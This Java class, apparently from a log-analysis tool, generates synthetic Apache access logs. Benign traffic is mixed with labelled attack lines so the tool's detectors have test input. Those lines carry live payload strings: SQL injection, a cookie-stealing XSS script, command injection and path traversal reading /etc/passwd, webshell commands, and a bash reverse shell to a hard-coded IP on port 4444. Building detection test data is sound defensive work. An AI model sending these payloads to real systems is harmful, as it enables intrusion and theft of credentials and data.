package com.loglens.web;

import com.loglens.log.TimeParse;

import java.time.Instant;
import java.time.ZoneId;
import java.time.ZonedDateTime;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Random;

/**
 * 内置样例日志生成器：Apache Combined (CLF)，时间字段自带 +0800，
 * 并嵌入边界时间行（23:59:59 / 00:00:00 / 年界 / 闰日）、跨偏移行（+0000，字面时间按 UTC 写入）、
 * 无偏移括号行（字面时间按 Asia/Shanghai 写入），覆盖全部威胁类型。
 * 生成端保证：字面时间 == TimeParse.fmt(该行 epoch) 在该行偏移下的正确换算。
 */
public final class SampleLogGenerator {

    private static final ZoneId Z8 = ZoneId.of("Asia/Shanghai");
    private static final DateTimeFormatter CLF8 =
            DateTimeFormatter.ofPattern("dd/MMM/yyyy:HH:mm:ss", Locale.ENGLISH).withZone(Z8);
    private static final DateTimeFormatter CLF0 =
            DateTimeFormatter.ofPattern("dd/MMM/yyyy:HH:mm:ss", Locale.ENGLISH).withZone(ZoneId.of("UTC"));

    private SampleLogGenerator() {}

    public static List<String> generate(int n) {
        List<String> lines = new ArrayList<>(n + 96);
        long now = System.currentTimeMillis();
        long base = now - 72L * 3600_000L; // 3 天前开始
        Random rnd = new Random(20261215L);

        String[] ips = {"116.179.32.33", "192.141.188.215", "113.24.225.14", "116.179.32.196",
                "113.24.225.98", "111.225.214.216", "52.81.123.237", "45.148.121.88",
                "185.220.101.5", "91.240.118.3", "8.210.44.12", "59.63.188.35"};
        String[] uris = {"/index.html", "/show.php?/ArTicle/details/20261209-073474.shtml",
                "/upload/portal/20261028/cf9706c28a.png", "/api/v1/user/list", "/static/js/app.js",
                "/css/app.css", "/favicon.ico", "/login", "/portal/list?id=1024"};
        String[] uas = {"Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1)",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36",
                "Mozilla/5.0 (X11; Linux x86_64) Firefox/118.0"};
        String[] methods = {"GET", "GET", "GET", "GET", "POST", "HEAD", "PUT", "DELETE"};

        for (int i = 0; i < n; i++) {
            long t = base + (long) (Math.abs(rnd.nextLong() % (72L * 3600_000L)));
            lines.add(clf(t, ips[rnd.nextInt(ips.length)],
                    methods[rnd.nextInt(methods.length)],
                    uris[rnd.nextInt(uris.length)],
                    rnd.nextInt(100) < 85 ? 200 : (rnd.nextInt(2) == 0 ? 404 : 500),
                    200 + rnd.nextInt(500_000), "-", uas[rnd.nextInt(uas.length)], "+0800"));
        }

        // ---- 攻击行（全部威胁类型） ----
        String attacker = "45.148.121.88";
        String attacker2 = "185.220.101.5";
        for (int i = 0; i < 30; i++) { // SQL注入
            long t = base + 10_000_000L + i * 1000L;
            lines.add(clf(t, attacker, "GET",
                    "/news.php?id=1%27%20union%20select%20concat(0x7e,user(),0x7e),1,2,3%23", 200, 512, "-",
                    "sqlmap/1.6#stable (http://sqlmap.org)", "+0800"));
        }
        for (int i = 0; i < 20; i++) { // XSS
            long t = base + 20_000_000L + i * 1000L;
            lines.add(clf(t, attacker, "GET",
                    "/search.php?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200, 431, "-", uas[1], "+0800"));
        }
        for (int i = 0; i < 15; i++) { // 命令注入
            long t = base + 30_000_000L + i * 1000L;
            lines.add(clf(t, attacker, "GET",
                    "/ping.php?host=127.0.0.1;cat%20/etc/passwd", 200, 390, "-", uas[2], "+0800"));
        }
        for (int i = 0; i < 15; i++) { // 路径遍历
            long t = base + 40_000_000L + i * 1000L;
            lines.add(clf(t, attacker, "GET",
                    "/download.php?f=../../../../etc/passwd", 200, 890, "-", uas[2], "+0800"));
        }
        for (int i = 0; i < 25; i++) { // 敏感文件
            long t = base + 50_000_000L + i * 1000L;
            lines.add(clf(t, attacker2, "GET",
                    i % 5 == 0 ? "/.git/config" : (i % 5 == 1 ? "/.env" : (i % 5 == 2 ? "/backup.zip"
                            : (i % 5 == 3 ? "/phpinfo.php" : "/admin/.htaccess"))), 200, 128, "-", "nmap scanning host", "+0800"));
        }
        for (int i = 0; i < 12; i++) { // Webshell访问（GET/POST shell 文件名，参数不触发执行规则）
            long t = base + 60_000_000L + i * 1000L;
            lines.add(clf(t, attacker, i % 2 == 0 ? "GET" : "POST",
                    i % 3 == 0 ? "/wso.php" : (i % 3 == 1 ? "/shell.php" : "/cmd.jsp"), 200, 96,
                    "-", "Mozilla/5.0 (AntSword)", "+0800"));
        }
        for (int i = 0; i < 10; i++) { // Webshell执行（POST + exec/cmd 参数）
            long t = base + 61_000_000L + i * 1000L;
            lines.add(clf(t, attacker, "POST",
                    i % 2 == 0 ? "/shell.php?cmd=whoami" : "/cmd.jsp?exec=cat%20/etc/passwd", 200, 140,
                    "-", "AntSword/v2.1.15", "+0800"));
        }
        // 暴力破解：60秒内 401 ≥ 10 次
        long tBrute = base + 70_000_000L;
        for (int i = 0; i < 26; i++) {
            lines.add(clf(tBrute + i * 2000L, "91.240.118.3", "POST", "/wp-login.php", 401, 188, "-", uas[0], "+0800"));
        }
        // 端口扫描：1分钟内 ≥50 个不同路径
        long tScan = base + 80_000_000L;
        for (int i = 0; i < 60; i++) {
            lines.add(clf(tScan + i * 900L, "8.210.44.12", "GET", "/probe_" + i + ".php", 404, 0, "-", "masscan/1.3", "+0800"));
        }
        for (int i = 0; i < 6; i++) { // 反弹Shell
            long t = base + 90_000_000L + i * 1000L;
            lines.add(clf(t, attacker, "GET",
                    "/api/exec?c=bash%20-i%20>&%20/dev/tcp/45.148.121.88/4444%200>&1", 200, 64, "-", uas[2], "+0800"));
        }

        // ---- 边界时间行（+0800） ----
        long[] edges = {
                utcOf(2026, 12, 31, 23, 59, 59, 0),   // 年界前 1 秒
                utcOf(2027, 1, 1, 0, 0, 0, 0),        // 年界
                utcOf(2028, 2, 29, 12, 30, 0, 0),     // 闰日
                utcOf(2026, 3, 1, 0, 0, 0, 0),        // 月界
                now - 1000L,
                now
        };
        for (long t : edges) {
            lines.add(clf(t, "116.179.32.33", "GET", "/boundary/edge-" + t + ".html", 200, 1000, "-", uas[0], "+0800"));
        }

        // ---- 跨偏移行：字面时间按 UTC 写入，行内偏移 +0000；显示应为其 +8h ----
        for (int i = 0; i < 3; i++) {
            ZonedDateTime z = ZonedDateTime.of(2026, 12, 14, 2, 30, i, 0, ZoneId.of("UTC"));
            long t = z.toInstant().toEpochMilli();
            lines.add(clf(t, "52.81.123.237", "GET", "/cross-offset/t" + i + ".html", 200, 700, "-", uas[0], "+0000"));
        }

        // ---- 无偏移括号行：字面时间按 Asia/Shanghai 写入，解析按默认时区，显示应与字面一致 ----
        for (int i = 0; i < 3; i++) {
            ZonedDateTime z = ZonedDateTime.of(2026, 12, 14, 9, 15, i, 0, Z8);
            long t = z.toInstant().toEpochMilli();
            lines.add(clf(t, "59.63.188.35", "GET", "/no-offset/t" + i + ".html", 200, 500, "-", uas[0], ""));
        }
        return lines;
    }

    private static long utcOf(int y, int mo, int d, int h, int mi, int s, int ms) {
        return ZonedDateTime.of(y, mo, d, h, mi, s, ms * 1000_000, Z8).toInstant().toEpochMilli();
    }

    /** offset：+0800 / +0000 / ""（无偏移）。字面时间按对应时区渲染，与真实采集器行为一致。 */
    private static String clf(long t, String ip, String method, String uri, int status, long bytes,
                              String referer, String ua, String offset) {
        String wall;
        if (offset.equals("+0800")) wall = CLF8.format(Instant.ofEpochMilli(t));
        else if (offset.equals("+0000")) wall = CLF0.format(Instant.ofEpochMilli(t));
        else wall = CLF8.format(Instant.ofEpochMilli(t)); // 无偏移行按 Asia/Shanghai 写
        String off = offset.isEmpty() ? "" : " " + offset;
        return ip + " - - [" + wall + off + "] \"" + method + " " + uri
                + " HTTP/1.1\" " + status + " " + bytes + " \"" + referer + "\" \"" + ua + "\"";
    }
}
